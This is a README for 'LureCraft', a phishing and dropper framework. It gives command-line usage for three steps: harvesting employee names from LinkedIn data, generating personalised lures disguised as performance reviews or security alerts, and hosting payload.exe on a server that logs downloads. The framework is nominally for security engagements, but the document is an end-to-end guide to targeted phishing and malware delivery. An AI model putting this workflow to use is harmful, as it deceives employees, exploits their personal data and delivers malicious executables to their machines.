# LureCraft

LureCraft is an OSINT-driven Phishing and Dropper Framework.

## Description

This project is designed to assist with offensive security engagements by automating the process of gathering intelligence on a target organization and using that intelligence to craft and deliver convincing phishing lures.

## Core Components

*   **OSINT Engine:** A tool to parse large datasets to identify potential targets.
*   **Lure Generator:** A tool to create personalized phishing lures from the OSINT data.
*   **Payload Server:** A simple web server to host payloads and log download attempts.

## Setup

1.  **Install Dependencies:**
    ```bash
    python3 -m venv venv
    source venv/bin/activate
    pip install -r requirements.txt
    ```

## Workflow

The intended workflow is a three-step process:

1.  **Parse Data:** Use the **OSINT Engine** to find employees of a target company.
2.  **Generate Lures:** Use the **Lure Generator** to create personalized `.url` files and email drafts for those employees.
3.  **Serve Payload:** Use the **Payload Server** to host your payload and deliver it when a target clicks the link.

---

## Usage

### 1. OSINT Engine (`linkedin_parser.py`)

This script parses a large JSON file containing LinkedIn data to find employees of a specific company.

**Example:**
```bash
python linkedin_parser.py --data-file /path/to/linkedin_data.json --company "CyberCorp" --output-file cybercorp_employees.csv
```

### 2. Lure Generator (`lure_generator.py`)

This script takes the CSV from the OSINT engine and creates personalized `.url` and email files.

**Arguments:**
*   `--input-file`: Path to the employee CSV file.
*   `--payload-url`: The URL to embed in the lures (pointing to your payload server).
*   `--template`: The name of the lure template to use.
*   `--output-dir`: The directory to save the generated files.

**Available Templates:**
*   `performance_review`: A lure disguised as a Q4 performance review link.
*   `phishing_alert`: A "double bluff" lure disguised as a security alert.

**Example:**
```bash
python lure_generator.py \
  --input-file cybercorp_employees.csv \
  --payload-url "http://<your_server_ip>:8080/download/payload.exe" \
  --template phishing_alert \
  --output-dir lures
```

### 3. Payload Server (`payload_server.py`)

This is a simple web server that serves files from a `payloads/` directory and logs all download attempts.

**Setup:**
1.  Place your payload (e.g., `payload.exe`) inside the `payloads/` directory.
2.  Run the server: `python payload_server.py`

All download attempts are logged to `payload_server.log` and the console.
